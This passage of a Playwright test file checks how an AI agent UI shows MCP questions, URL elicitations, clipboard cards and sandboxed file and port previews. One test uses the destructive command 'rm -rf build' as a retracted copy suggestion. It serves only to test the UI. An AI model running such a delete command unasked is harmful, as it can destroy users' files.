  await expect(agentMessages(page).filter({ hasText: 'Thanks, going with that. Backoff: Exponential, capped.' })).toBeVisible();
});

test("an MCP server's question is a question card, and its answer reaches it", async ({ page }) => {
  await page.setViewportSize({ width: 1400, height: 900 });
  const prompt = 'An MCP server asks me something in sloppod';
  const id = await createSession(page, prompt);
  await finishTurn(page);
  await page.request.delete('/_mock/answers');
  const sidebar = page.getByRole('navigation', { name: 'Sessions' });
  // By href, since other tests' sessions are in the list too.
  const row = sidebar.locator(`a[href$="/sessions/${id}"]`);

  // The server asks while its tool call runs, as an agent forwards it: blocking, so the session waits on it (#481).
  await page.request.post(`/_mock/elicit?session=${id}&server=docs`);
  const card = questionCard(page);
  await expect(card).toBeVisible();
  await expect(card.getByTestId('question-asker')).toHaveText('docs asks. The agent’s turn is held until you answer.');
  // The same waiting as an ask_user question: the same count, and the same place in the list. The badge shows the
  // phase a blocking request puts the session in, as it does for a permission request.
  await expect(phase(page)).toHaveAttribute('data-phase', 'waiting');
  await expect(page.getByTestId('activity')).toHaveText('Waiting for your answer');
  const [asking] = ((await (await page.request.get('/api/v1/sessions')).json()) as { id: string; waiting: { questions: number } }[]).filter(
    (candidate) => candidate.id === id,
  );
  expect(asking.waiting.questions).toBe(1);
  await expect(page.getByTestId('session-group').filter({ hasText: 'Waiting on you' })).toHaveCount(1);
  await expect(row.getByTestId('phase')).toHaveText('Waiting');
  await expect(page.getByTestId('tool-call').filter({ hasText: 'docs' })).toHaveCount(1);

  await questionField(page, 'question_0').getByRole('radio', { name: 'production' }).check();
  await card.getByRole('button', { name: 'Answer' }).click();
  await expect(card).toBeHidden();
  await expect(phase(page)).toHaveAttribute('data-phase', 'idle');

  // What reached the server is what the user picked.
  const answers = await (await page.request.get('/_mock/answers')).json();
  expect(answers.at(-1)).toMatchObject({ server: 'docs', mode: 'form' });
  expect(answers.at(-1).result).toMatchObject({ action: 'accept', content: { question_0: 'production' } });

  // A question the runtime couldn't tell a server for stays generic, rather than naming one it guessed.
  await page.request.post(`/_mock/elicit?session=${id}&server=-`);
  await expect(card.getByTestId('question-asker')).toHaveText('A tool asks. The agent’s turn is held until you answer.');
  await card.getByRole('button', { name: 'Skip' }).click();
  await expect(card).toBeHidden();

  // An ask_user question is the agent's own, and carries nothing about a tool: the card says nothing extra either.
  await page.request.post(`/_mock/ask?session=${id}`);
  await expect(card).toBeVisible();
  await expect(card.getByTestId('question-asker')).toHaveCount(0);
});

test('a URL elicitation shows where the link goes, and Done or Decline answers it', async ({ page }) => {
  await page.setViewportSize({ width: 1400, height: 900 });
  const id = await createSession(page, 'An MCP server asks me to open a link');
  await finishTurn(page);
  await page.request.delete('/_mock/answers');
  const link = 'https://logs.example.com/oauth/authorize?state=xyz';
  await page.request.post(`/_mock/elicit?session=${id}&server=victorialogs&mode=url&link=${encodeURIComponent(link)}`);

  const card = questionCard(page);
  await expect(card).toBeVisible();
  await expect(card.getByTestId('question-asker')).toContainText('victorialogs asks');
  // The host is what the user is really being sent to, and the whole URL is there to be read before they go.
  await expect(card.getByTestId('question-url-host')).toHaveText('logs.example.com');
  await expect(card.getByTestId('question-url-open')).toHaveAttribute('href', link);
  await expect(card.getByTestId('question-url-open')).toHaveAttribute('target', '_blank');
  await expect(card).toContainText(link);

  await card.getByRole('button', { name: 'Decline' }).click();
  await expect(card).toBeHidden();
  await page.request.post(`/_mock/elicit?session=${id}&server=victorialogs&mode=url&link=${encodeURIComponent(link)}`);
  await expect(questionCard(page).getByTestId('question-url-host')).toHaveText('logs.example.com');
  await questionCard(page).getByRole('button', { name: 'Done' }).click();
  await expect(questionCard(page)).toBeHidden();

  const answers: { result: unknown }[] = await (await page.request.get('/_mock/answers')).json();
  expect(answers.map((answer) => answer.result)).toEqual([{ action: 'decline' }, { action: 'accept' }]);
});

test('two servers\' URL questions named the same are both the user\'s to answer', async ({ page }) => {
  const id = await createSession(page, 'Two servers want a link from me in sloppod');
  await finishTurn(page);
  await page.request.delete('/_mock/answers');
  // Each server names its own elicitation, and both pick the same one: what tells them apart is sloppod's own id for
  // each request, so the UI holds both rather than the second replacing the first (#481).
  for (const server of ['logs', 'docs']) {
    await page.request.post(`/_mock/elicit?session=${id}&mode=url&server=${server}&id=login`);
  }

  const card = questionCard(page);
  await expect(card.getByTestId('question-asker')).toContainText('logs asks');
  await expect(card.getByTestId('questions-queued')).toContainText('One more request after this');
  // A completion names the shared id and nothing about which server asked it: settling either would be a guess, so
  // both are still the user's to answer (#481).
  expect((await page.request.post(`/_mock/complete?session=${id}&id=login`)).status()).toBe(409);
  await expect(card.getByTestId('question-asker')).toContainText('logs asks');
  await card.getByRole('button', { name: 'Done' }).click();
  // The other is still there to answer: keyed on the server's own id, it was dropped when the second arrived.
  await expect(card.getByTestId('question-asker')).toContainText('docs asks');
  await card.getByRole('button', { name: 'Done' }).click();
  await expect(card).toBeHidden();

  const answers: { server: string; result: unknown }[] = await (await page.request.get('/_mock/answers')).json();
  expect(answers.map((answer) => [answer.server, answer.result])).toEqual([
    ['logs', { action: 'accept' }],
    ['docs', { action: 'accept' }],
  ]);
});

test('a URL question the server finishes itself closes the card, and the chat says so', async ({ page }) => {
  const id = await createSession(page, 'A server finishes its link in sloppod');
  await finishTurn(page);
  await page.request.delete('/_mock/answers');
  await page.request.post(`/_mock/elicit?session=${id}&mode=url&server=logs&id=login`);
  const card = questionCard(page);
  await expect(card).toBeVisible();
  await expect(phase(page)).toHaveAttribute('data-phase', 'waiting');

  // The user opened the link and finished there: the server says so and the agent passes it on, so there's nothing
  // left to answer — the card goes, nothing waits on the user, and the chat says what happened (#481).
  await page.request.post(`/_mock/complete?session=${id}&id=login`);
  await expect(card).toBeHidden();
  await expect(phase(page)).toHaveAttribute('data-phase', 'idle');
  // A notice in the chat, as `withdraw_question`'s is: the card going isn't the only sign it was done.
  const notice = page.getByTestId('notice');
  await expect(notice).toContainText('Link completed');
  await expect(notice).toContainText('The server finished what it asked for through the link.');

  // And the request the agent was holding is answered as the user having completed it.
  const answers: { server: string; mode: string; result: unknown }[] = await (await page.request.get('/_mock/answers')).json();
  expect(answers).toEqual([{ server: 'logs', mode: 'url', question: expect.any(String), result: { action: 'accept' } }]);
});

test('a highlight shows as a card in the chat and in the for-you list, and is still there after a reload', async ({ page }) => {
  await page.setViewportSize({ width: 1920, height: 1000 });
  const prompt = 'Highlight: Your question about mise tools: use `mise use`, see https://mise.jdx.dev';
  const id = await createSession(page, prompt);
  const card = page.getByTestId('highlight-card');
  const item = page.getByTestId('side-panel').getByTestId('highlight-item');
  await expect(card).toContainText('Your question about mise tools');
  await expect(card.getByRole('link', { name: 'https://mise.jdx.dev' })).toBeVisible();
  await expect(item).toContainText('Your question about mise tools');
  // The tool call is the card, not another row beside it.
  await expect(page.getByTestId('tool-call').filter({ hasText: 'highlight' })).toHaveCount(0);
  await expect(phase(page)).toHaveAttribute('data-phase', 'idle');
  await expect(phase(page)).toHaveText('Waiting on you');
  await expect(phase(page)).toHaveAttribute('title', /1 highlight/);

  await page.reload();
  await expect(page).toHaveURL(new RegExp(id));
  await expect(page.getByTestId('highlight-card')).toContainText('Your question about mise tools');
  await expect(page.getByTestId('side-panel').getByTestId('highlight-item')).toHaveCount(1);
  await expect(phase(page)).toHaveText('Waiting on you');
});

test('text the agent gives to copy shows as a card whose Copy button puts it on the clipboard', async ({ page, context }) => {
  await context.grantPermissions(['clipboard-read', 'clipboard-write']);
  const lines = Array.from({ length: 10 }, (_, i) => `echo ${i + 1}`);
  const id = await createSession(page, `Copy: Commands to run | ${lines.join('\\n')}`);
  const card = page.getByTestId('clipboard-card');
  await expect(card.getByTestId('clipboard-label')).toHaveText('Commands to run');
  // Its first lines show; the rest unfold.
  await expect(card.getByTestId('clipboard-text')).toContainText('echo 8');
  await expect(card.getByTestId('clipboard-text')).not.toContainText('echo 9');
  await card.getByRole('button', { name: 'Show all 10 lines' }).click();
  await expect(card.getByTestId('clipboard-text')).toContainText('echo 10');
  // The tool call is the card, not another row beside it, and nothing waits on the user.
  await expect(page.getByTestId('tool-call').filter({ hasText: 'copy_to_clipboard' })).toHaveCount(0);
  await expect(phase(page)).toHaveAttribute('data-phase', 'idle');
  await expect(phase(page)).not.toHaveText('Waiting on you');

  await card.getByRole('button', { name: 'Copy' }).click();
  await expect(card.getByRole('status')).toHaveText('Copied to your clipboard');
  expect(await page.evaluate(() => navigator.clipboard.readText())).toBe(lines.join('\n'));

  // It stays in the chat, to copy again later.
  await page.reload();
  await expect(page).toHaveURL(new RegExp(id));
  await expect(page.getByTestId('clipboard-card').getByRole('button', { name: 'Copy' })).toBeVisible();

  // A denied clipboard says so.
  await page.evaluate(() => {
    navigator.clipboard.write = () => Promise.reject(new DOMException('Denied', 'NotAllowedError'));
    navigator.clipboard.writeText = () => Promise.reject(new DOMException('Denied', 'NotAllowedError'));
  });
  await page.getByTestId('clipboard-card').getByRole('button', { name: 'Copy' }).click();
  await expect(page.getByTestId('clipboard-card').getByRole('status')).toHaveText("Couldn't copy: the browser refused");
});

test('text to copy the agent took back stays in the chat, muted with the reason, and has no Copy button', async ({ page }) => {
  const id = await createSession(page, 'Copy (retract): Command to run | rm -rf build | That would delete the wrong directory');
  const card = page.getByTestId('clipboard-card');
  await expect(card).toHaveAttribute('data-retracted', 'true');
  await expect(card.getByTestId('clipboard-retraction')).toHaveText('Retracted: That would delete the wrong directory');
  await expect(card.getByTestId('clipboard-text')).toHaveText('rm -rf build');
  await expect(card.getByRole('button', { name: 'Copy' })).toHaveCount(0);

  await page.reload();
  await expect(page).toHaveURL(new RegExp(id));
  await expect(page.getByTestId('clipboard-card')).toHaveAttribute('data-retracted', 'true');
});

test('a shown image shows inline in the chat, opens full size, downloads, and says how old it is once parked', async ({ page }) => {
  await page.setViewportSize({ width: 1400, height: 900 });
  const id = await createSession(page, 'Show: out/chart.png');
  const card = page.getByTestId('shown-card');
  await expect(card).toHaveAttribute('data-kind', 'image');
  await expect(card.getByTestId('shown-name')).toHaveText('chart.png');
  const image = card.getByTestId('shown-image');
  await expect(image).toHaveAttribute('src', new RegExp(`/api/v1/sessions/${id}/shown/[0-9a-f-]+\\?v=`));
  await expect.poll(() => image.evaluate((img: HTMLImageElement) => img.complete && img.naturalWidth)).toBe(1);
  // The call is the card, not a tool call beside it, and it isn't folded away.
  await expect(page.getByTestId('tool-call').filter({ hasText: 'show_user' })).toHaveCount(0);
  await expect(card.getByTestId('shown-as-of')).toHaveCount(0);

  // Full size in the pane, from the files host.
  await image.click();
  await expect(page.getByTestId('pane-title')).toHaveText('chart.png');
  await expect.poll(() => paneFrame(page).locator('img').evaluate((img: HTMLImageElement) => img.naturalWidth)).toBe(1);
  await page.getByRole('button', { name: 'Close the pane' }).click();
  await expect(page.getByTestId('pane')).toHaveCount(0);

  const download = page.waitForEvent('download');
  await card.getByTestId('shown-download').click();
  expect((await download).suggestedFilename()).toBe('chart.png');

  await page.getByRole('button', { name: 'Session actions' }).click();
  await page.getByRole('menuitem', { name: 'Park' }).click();
  await expect(phase(page)).toHaveAttribute('data-phase', 'parked');
  await expect(card.getByTestId('shown-as-of')).toContainText('as of');
});

test('a shown image shown again loads its new version in the cards before', async ({ page }) => {
  await createSession(page, 'Show: out/chart.png');
  await expect(agentMessages(page).filter({ hasText: 'Those are the files.' })).toBeVisible();
  const first = page.getByTestId('shown-card').first().getByTestId('shown-image');
  const before = await first.getAttribute('src');
  const box = page.getByRole('textbox', { name: 'Prompt' });
  await box.fill('Show: out/chart.png');
  await box.press('Enter');
  await expect(page.getByTestId('shown-card')).toHaveCount(2);
  // The same record, read again: both cards ask for it as of the new read.
  await expect(first).not.toHaveAttribute('src', before!);
  const srcs = await page.getByTestId('shown-image').evaluateAll((images) => images.map((img) => img.getAttribute('src')));
  expect(srcs[0]).toBe(srcs[1]);
});

test('a shown file that is not a raster image is a card with its name, size, type and a download', async ({ page }) => {
  await createSession(page, 'Show: out/report.pdf');
  const card = page.getByTestId('shown-card');
  await expect(card).toHaveAttribute('data-kind', 'file');
  await expect(card.getByTestId('shown-name')).toHaveText('report.pdf');
  await expect(card.getByTestId('shown-meta')).toHaveText('584 B · application/pdf');
  await expect(card.locator('img')).toHaveCount(0);
  await expect(card.getByTestId('shown-download')).toHaveAttribute('href', /\/shown\/[0-9a-f-]+\?download$/);
  const download = page.waitForEvent('download');
  await card.getByTestId('shown-download').click();
  expect((await download).suggestedFilename()).toBe('report.pdf');
});

test('a shown file the agent took back stays in the chat, muted with the reason, with nothing to open', async ({ page }) => {
  const id = await createSession(page, 'Show (retract): out/chart.png | The wrong chart');
  const card = page.getByTestId('shown-card');
  await expect(card).toHaveAttribute('data-retracted', 'true');
  await expect(card.getByTestId('shown-retraction')).toHaveText('Retracted: The wrong chart');
  await expect(card.locator('img')).toHaveCount(0);
  await expect(card.getByTestId('shown-download')).toHaveCount(0);

  await page.reload();
  await expect(page).toHaveURL(new RegExp(id));
  await expect(page.getByTestId('shown-card')).toHaveAttribute('data-retracted', 'true');
});

/** What the pane beside the chat shows: its sandboxed frame on the preview origin (ADR 34). */
const paneFrame = (page: Page) => page.frameLocator('[data-testid="pane-frame"]');

/** Turns the mock deployment's preview domain off for one test, and on again after it. */
async function previewsOff(page: Page, run: () => Promise<void>) {
  await page.request.post('/_mock/previews?off=1');
  try {
    await run();
  } finally {
    await page.request.post('/_mock/previews?off=0');
  }
}

test('without previews a shown image opens full size in a dialog, and a port says it can not open', async ({ page }) => {
  await previewsOff(page, async () => {
    await createSession(page, 'Show: out/chart.png, :5173');
    const image = page.getByTestId('shown-image');
    await image.click();
    await expect(page.getByTestId('shown-full').locator('img')).toBeVisible();
    await page.keyboard.press('Escape');
    await expect(page.getByTestId('shown-full')).toHaveCount(0);
    await expect(page.getByTestId('pane')).toHaveCount(0);
    const port = page.locator('[data-testid="shown-card"][data-kind="port"]');
    await expect(port.getByTestId('shown-unavailable')).toContainText('previews');
    await expect(page.getByTestId('shown-ports')).toHaveCount(0);
  });
});

test('a shown STL renders inline in its 3D viewer, framed from the files host, and in the pane', async ({ page }) => {
  await page.setViewportSize({ width: 1800, height: 900 });
  await createSession(page, 'Show: out/cube.stl');
  const card = page.getByTestId('shown-card');
  await expect(card).toHaveAttribute('data-kind', 'viewer');
  await expect(card.getByTestId('shown-viewer')).toHaveAttribute('data-viewer', 'model');
  const frame = card.getByTestId('shown-viewer-frame');
  // On the files host, another origin than the UI's.
  await expect(frame).toHaveAttribute('src', /^http:\/\/127\.0\.0\.1:\d+\/_sloppod\/auth\?token=/);
  const viewer = card.frameLocator('[data-testid="shown-viewer-frame"]');
  await expect(viewer.locator('body')).toHaveAttribute('data-state', 'ready');
  await expect(viewer.locator('body')).toHaveAttribute('data-triangles', '12');
  await expect(viewer.getByTestId('viewer-summary')).toHaveText('20 × 20 × 20 mm · 12 triangles');
  await expect(viewer.locator('canvas')).toBeVisible();
  await expect(card.getByTestId('shown-download')).toBeVisible();

  await card.getByTestId('shown-open').click();
  await expect(paneFrame(page).locator('body')).toHaveAttribute('data-state', 'ready');
  await expect(paneFrame(page).getByTestId('viewer-summary')).toHaveText('20 × 20 × 20 mm · 12 triangles');
});

test('the wheel over an inline model scrolls the chat', async ({ page }) => {
  await page.setViewportSize({ width: 1280, height: 500 });
  await createSession(page, 'Show: out/cube.stl');
  const card = page.getByTestId('shown-card');
  const viewer = card.frameLocator('[data-testid="shown-viewer-frame"]');
  await expect(viewer.locator('body')).toHaveAttribute('data-state', 'ready');
  const scroller = page.getByTestId('transcript-scroller');
  const scrollTop = () => scroller.evaluate((element) => element.scrollTop);
  await scroller.evaluate((element) => (element.scrollTop = element.scrollHeight));
  const bottom = await scrollTop();
  expect(bottom).toBeGreaterThan(0);
  await card.getByTestId('shown-viewer-frame').hover();
  await expect
    .poll(async () => {
      await page.mouse.wheel(0, -200);
      return scrollTop();
    })
    .toBeLessThan(bottom);
});

test('a shown Markdown document renders inline as a still preview, and in full in the pane', async ({ page }) => {
  await page.setViewportSize({ width: 1800, height: 900 });
  await createSession(page, 'Show: out/plan.md');
  const card = page.getByTestId('shown-card');
  await expect(card).toHaveAttribute('data-kind', 'viewer');
  await expect(card.getByTestId('shown-viewer')).toHaveAttribute('data-viewer', 'markdown');
  await expect(card.getByTestId('shown-viewer-frame')).toHaveAttribute('src', /^http:\/\/127\.0\.0\.1:\d+\/_sloppod\/auth\?token=/);
  const viewer = card.frameLocator('[data-testid="shown-viewer-frame"]');
  await expect(viewer.locator('body')).toHaveAttribute('data-state', 'ready');
  const doc = viewer.getByTestId('markdown');
  await expect(doc.locator('h1')).toHaveText('The plan');
  await expect(doc.locator('code.hljs.language-rust')).toBeVisible();
  await expect(doc.locator('table td').first()).toHaveText('one');
  // Raw HTML shows as the text it was written as, and nothing in it runs.
  await expect(doc).toContainText('<script>');
  await expect(doc.locator('script, img')).toHaveCount(0);
  expect(await doc.evaluate(() => document.title)).toBe('plan.md');
  // Only links to the web go anywhere: the files host has nothing beside the one file.
  await expect(doc.getByText('the web')).toHaveAttribute('href', 'https://example.com/page');
  // An image from the web is a link to it, as in the chat, never loaded.
  await expect(doc.getByText('a photo')).toHaveAttribute('href', 'https://example.com/photo.png');
  for (const text of ['design', 'section below', 'a diagram']) {
    await expect(doc.getByText(text, { exact: true })).not.toHaveAttribute('href', /./);
  }
  // A long document is cut off at the card's height, faded, and doesn't scroll there.
  await expect(viewer.locator('body')).toHaveClass(/\bcut\b/);
  expect((await card.getByTestId('shown-viewer-frame').boundingBox())?.height).toBeCloseTo(320, 0);

  await card.getByTestId('shown-viewer-open').click();
  const pane = paneFrame(page);
  await expect(pane.getByTestId('markdown').locator('h1')).toHaveText('The plan');
  await expect(pane.locator('body')).not.toHaveClass(/\bcut\b/);
  const scrolls = await pane.locator('#viewer').evaluate((element) => element.scrollHeight > element.clientHeight);
  expect(scrolls).toBe(true);

  // A web link opens in a tab of its own, cut off from the document, which stays in the pane, whether or not the site may be framed.
  await page.context().route('https://example.com/**', (route) =>
    route.fulfill({ contentType: 'text/html', headers: { 'x-frame-options': 'DENY' }, body: '<p>elsewhere</p>' }),
  );
  const [tab] = await Promise.all([page.context().waitForEvent('page'), pane.getByText('the web').click()]);
  await tab.waitForURL('https://example.com/page');
  expect(await tab.evaluate(() => window.opener)).toBeNull();
  await expect(pane.getByTestId('markdown').locator('h1')).toHaveText('The plan');
});

test('a short Markdown document takes only its own height in the card', async ({ page }) => {
  await createSession(page, 'Show: out/short.md');
  const card = page.getByTestId('shown-card');
  const viewer = card.frameLocator('[data-testid="shown-viewer-frame"]');
  await expect(viewer.getByTestId('markdown').locator('h1')).toHaveText('Short note');
  await expect.poll(async () => (await card.getByTestId('shown-viewer').boundingBox())?.height).toBeLessThan(200);
  await expect(viewer.locator('body')).not.toHaveClass(/\bcut\b/);
});

test('without previews a shown Markdown document is a plain card', async ({ page }) => {
  await previewsOff(page, async () => {
    await createSession(page, 'Show: out/plan.md');
    const card = page.getByTestId('shown-card');
    await expect(card).toHaveAttribute('data-kind', 'file');
    await expect(card.getByTestId('shown-viewer')).toHaveCount(0);
  });
});

test('plain text and a page with no background of its own can be read in the pane in the dark theme @firefox', async ({ page }) => {
  await page.setViewportSize({ width: 1800, height: 900 });
  await page.emulateMedia({ colorScheme: 'dark' });
  await createSession(page, 'Show: out/server.log, out/page.html');
  await expect(page.locator('html')).toHaveClass(/dark/);
  for (const [name, text] of [
    ['server.log', 'The log of server.log'],
    ['page.html', 'page.html'],
  ]) {
    await page.getByTestId('shown-card').filter({ hasText: name }).getByTestId('shown-open').click();
    const body = paneFrame(page).locator('body');
    await expect(body).toContainText(text);
    const frame = page.getByTestId('pane-frame');
    const shown = await frame.screenshot();
    await body.evaluate((element) => (element.style.visibility = 'hidden'));
    // Text drawn in the colour it's drawn on would look the same hidden.
    expect(shown.equals(await frame.screenshot()), name).toBe(false);
  }
});

test('without previews a shown STL is a plain card', async ({ page }) => {
  await previewsOff(page, async () => {
    await createSession(page, 'Show: out/cube.stl');
    const card = page.getByTestId('shown-card');
    await expect(card).toHaveAttribute('data-kind', 'file');
    await expect(card.getByTestId('shown-viewer')).toHaveCount(0);
    await expect(card.getByTestId('shown-download')).toBeVisible();
  });
});

test('a shown port opens in a sandboxed pane beside the chat', async ({ page }) => {
  await page.setViewportSize({ width: 1800, height: 900 });
  const id = await createSession(page, 'Show: :5173 Dev server');
  const card = page.locator('[data-testid="shown-card"][data-kind="port"]');
  await expect(card.getByTestId('shown-name')).toHaveText('Dev server');
  await expect(card.getByTestId('shown-meta')).toHaveText('port 5173');
  await card.getByTestId('shown-open').click();

  const pane = page.getByTestId('pane');
  await expect(pane).toHaveAttribute('data-docked', 'true');
  await expect(page.getByTestId('pane-title')).toHaveText('Dev server');
  // Beside the chat, not over it.
  const chat = (await page.getByTestId('transcript-scroller').boundingBox())!;
  const box = (await pane.boundingBox())!;
  expect(box.x).toBeGreaterThanOrEqual(chat.x + chat.width - 1);
  const frame = page.getByTestId('pane-frame');
  await expect(frame).toHaveAttribute('sandbox', 'allow-scripts allow-same-origin allow-forms allow-downloads');
  await expect(frame).toHaveAttribute('referrerpolicy', 'no-referrer');
  expect(await frame.getAttribute('allow')).toBeNull();
  await expect(paneFrame(page).locator('#served')).toHaveText(`Served on port 5173 of ${id.slice(0, 8)}`);
  // The frame is the preview host's own origin, not the UI's: its script can't reach the page around it.
  await expect(paneFrame(page).locator('#parent')).toHaveText('blocked');
  await expect(page.getByTestId('pane-as-of')).toHaveCount(0);
  await expect(pane.getByRole('link', { name: 'Download' })).toHaveCount(0);

  // A fresh login each time: reloading mints another.
  const before = await frame.getAttribute('src');
  await pane.getByRole('button', { name: 'Reload' }).click();
  await expect(page.getByTestId('pane-frame')).not.toHaveAttribute('src', before!);
  await expect(paneFrame(page).locator('#served')).toBeVisible();

  // Wider by dragging its edge.
  const handle = page.getByTestId('pane-resize');
  const edge = (await handle.boundingBox())!;
  await page.mouse.move(edge.x + edge.width / 2, edge.y + 100);
  await page.mouse.down();
  await page.mouse.move(edge.x - 100, edge.y + 100, { steps: 5 });
  await page.mouse.up();
  await expect.poll(async () => (await pane.boundingBox())!.width).toBeGreaterThan(box.width + 50);

  await pane.getByRole('button', { name: 'Close the pane' }).click();
  await expect(pane).toHaveCount(0);
});

test('the session header lists the ports shown, to open again, and drops one taken back', async ({ page }) => {
  await page.setViewportSize({ width: 1400, height: 900 });
  await createSession(page, 'Show: :5173 Dev server, :8000');
  await expect(agentMessages(page).filter({ hasText: 'Those are the files.' })).toBeVisible();
  await page.getByTestId('shown-ports').click();
  await expect(page.getByRole('menuitem')).toHaveText(['Dev server (port 5173)', 'Port 8000']);
  await page.getByRole('menuitem', { name: 'Port 8000' }).click();
  await expect(page.getByTestId('pane-title')).toHaveText('Port 8000');
  await expect(paneFrame(page).locator('#served')).toContainText('Served on port 8000');

  // Taken back: out of the list, and the pane showing it closes rather than minting for it again.
  const box = page.getByRole('textbox', { name: 'Prompt' });
  await box.fill('Show (retract): :8000 | The server stopped');
  await box.press('Enter');
  await expect(page.locator('[data-testid="shown-card"][data-kind="port"][data-retracted="true"]')).toHaveCount(2);
  await expect(page.getByTestId('pane')).toHaveCount(0);
  await page.getByTestId('shown-ports').click();
  await expect(page.getByRole('menuitem')).toHaveText(['Dev server (port 5173)']);
  await page.keyboard.press('Escape');
});

test('a shown HTML file opens in the pane, where its script can not reach the UI', async ({ page }) => {
  await page.setViewportSize({ width: 1400, height: 900 });
  await createSession(page, 'Show: out/page.html');
  const card = page.locator('[data-testid="shown-card"][data-kind="file"]');
  await expect(card.getByTestId('shown-meta')).toContainText('text/html');
  await card.getByTestId('shown-open').click();
  await expect(page.getByTestId('pane-title')).toHaveText('page.html');
  await expect(paneFrame(page).locator('#served')).toHaveText('page.html');
  await expect(paneFrame(page).locator('#parent')).toHaveText('blocked');
  const download = page.waitForEvent('download');
  await page.getByTestId('pane').getByRole('link', { name: 'Download' }).click();
  expect((await download).suggestedFilename()).toBe('page.html');
});

test('a shown SVG opens in the pane, and says how old it is once parked', async ({ page }) => {
  await page.setViewportSize({ width: 1400, height: 900 });
  await createSession(page, 'Show: out/chart.svg');
  const card = page.locator('[data-testid="shown-card"][data-kind="file"]');
  await expect(card.getByTestId('shown-meta')).toContainText('image/svg+xml');
  await card.getByTestId('shown-open').click();
  await expect(paneFrame(page).locator('#shape')).toHaveAttribute('fill', 'teal');
  const live = await page.getByTestId('pane-frame').getAttribute('src');
  await expect(page.getByTestId('pane-as-of')).toHaveCount(0);

  await page.getByRole('button', { name: 'Session actions' }).click();
  await page.getByRole('menuitem', { name: 'Park' }).click();
  await expect(phase(page)).toHaveAttribute('data-phase', 'parked');
  await expect(page.getByTestId('pane-as-of')).toContainText('as of');
  // What's framed is loaded again, as the copy the line says it is.
  await expect(page.getByTestId('pane-frame')).not.toHaveAttribute('src', live!);
  await expect(paneFrame(page).locator('#shape')).toBeVisible();
});

test('a shown file gone from a running pod says how old its copy is, in the pane and on the card', async ({ page }) => {
  await page.setViewportSize({ width: 1400, height: 900 });
  await createSession(page, 'Show (gone): out/chart.svg');
  await expect(agentMessages(page).filter({ hasText: 'Those are the files.' })).toBeVisible();
  await expect(phase(page)).not.toHaveAttribute('data-phase', 'parked');
  const card = page.locator('[data-testid="shown-card"][data-kind="file"]');
  await expect(card.getByTestId('shown-as-of')).toHaveCount(0);
  await card.getByTestId('shown-open').click();
  await expect(paneFrame(page).locator('#shape')).toBeVisible();
  // The session runs, but what the frame got is the copy: the records read again on its load say so.
  await expect(page.getByTestId('pane-as-of')).toContainText('as of');
  await expect(card.first().getByTestId('shown-as-of')).toContainText('as of');
  const copied = await page.getByTestId('pane-frame').getAttribute('src');

  // Written and shown again, it's framed live again, as the line no longer says otherwise.
  const box = page.getByRole('textbox', { name: 'Prompt' });
  await box.fill('Show: out/chart.svg');
  await box.press('Enter');
  await expect(agentMessages(page).filter({ hasText: 'Those are the files.' })).toHaveCount(2);
  await expect(page.getByTestId('pane-as-of')).toHaveCount(0);
  await expect(page.getByTestId('pane-frame')).not.toHaveAttribute('src', copied!);
  await expect(paneFrame(page).locator('#shape')).toBeVisible();
  await expect(card.getByTestId('shown-as-of')).toHaveCount(0);
});

test('open in new tab opens what the pane shows with a fresh login and no opener', async ({ page, context }) => {
  await page.setViewportSize({ width: 1400, height: 900 });
  const id = await createSession(page, 'Show: :5173');
  await page.locator('[data-testid="shown-card"][data-kind="port"]').getByTestId('shown-open').click();
  await expect(paneFrame(page).locator('#served')).toBeVisible();
  const framed = await page.getByTestId('pane-frame').getAttribute('src');
  const opened = context.waitForEvent('page');
  await page.getByTestId('pane').getByRole('button', { name: 'Open in new tab' }).click();
  const tab = await opened;
  await tab.waitForLoadState();
  await expect(tab.locator('#served')).toHaveText(`Served on port 5173 of ${id.slice(0, 8)}`);
  expect(await tab.evaluate(() => window.opener)).toBeNull();
  // Not the frame's login, which was used up: one of its own.
  expect(framed).toMatch(/token=/);
  await tab.close();
});

test('the pane covers the chat on a narrow screen, and closes back to it', async ({ page }) => {
  await page.setViewportSize({ width: 480, height: 800 });
  await createSession(page, 'Show: out/page.html');
  await page.locator('[data-testid="shown-card"][data-kind="file"]').getByTestId('shown-open').click();
  const pane = page.getByTestId('pane');
  await expect(pane).toHaveAttribute('data-docked', 'false');
  await expect(page.getByTestId('pane-resize')).toHaveCount(0);
  const box = (await pane.boundingBox())!;
  const screen = (await page.getByTestId('session-screen').boundingBox())!;
  expect(Math.round(box.width)).toBe(Math.round(screen.width));
  await expect(paneFrame(page).locator('#parent')).toHaveText('blocked');
  await pane.getByRole('button', { name: 'Close the pane' }).click();
  await expect(pane).toHaveCount(0);
  await expect(page.getByRole('textbox', { name: 'Prompt' })).toBeVisible();
});

test('a shown file the files host would only send as an attachment offers a download, not the pane', async ({ page }) => {
  await createSession(page, 'Show: out/data.bin');
  const card = page.locator('[data-testid="shown-card"][data-kind="file"]');
  await expect(card.getByTestId('shown-download')).toBeVisible();
  await expect(card.getByTestId('shown-open')).toHaveCount(0);
});

test('the docked pane keeps to the room beside the chat, whatever width was kept', async ({ page }) => {
  await page.goto('/');
  await page.evaluate(() => localStorage.setItem('sloppod.pane.width', '5000'));
  await page.setViewportSize({ width: 1000, height: 800 });
  await createSession(page, 'Show: out/page.html');
  await page.locator('[data-testid="shown-card"][data-kind="file"]').getByTestId('shown-open').click();
  const pane = page.getByTestId('pane');
  await expect(pane).toHaveAttribute('data-docked', 'true');
  const screen = (await page.getByTestId('session-screen').boundingBox())!;
  const box = (await pane.boundingBox())!;
  expect(box.x + box.width).toBeLessThanOrEqual(screen.x + screen.width + 1);
  expect(screen.width - box.width).toBeGreaterThanOrEqual(480 - 1);
  // Nor past it from the keyboard.
  await page.getByTestId('pane-resize').focus();
  for (let i = 0; i < 10; i++) await page.keyboard.press('Shift+ArrowLeft');
  expect(screen.width - (await pane.boundingBox())!.width).toBeGreaterThanOrEqual(480 - 1);
});

test('a shown PDF opens in the pane, or in a new tab where the browser can not show it framed @firefox @pdf-off', async ({ page, context, browserName }, testInfo) => {
  await page.setViewportSize({ width: 1400, height: 900 });
  await createSession(page, 'Show: out/report.pdf');
  await page.locator('[data-testid="shown-card"][data-kind="file"]').getByTestId('shown-open').click();
  await expect(page.getByTestId('pane-title')).toHaveText('report.pdf');
  // Firefox's viewer runs in the sandboxed frame (the config turns on the viewer Playwright's Firefox has off); Chromium's
  // refuses to, so it gets a new tab, as does a Firefox whose viewer is off (the `firefox-pdf-off` project).
  const framed = await page.evaluate(() => navigator.pdfViewerEnabled && /\bFirefox\//.test(navigator.userAgent));
  expect(framed).toBe(browserName === 'firefox' && testInfo.project.name !== 'firefox-pdf-off');
  if (framed) {
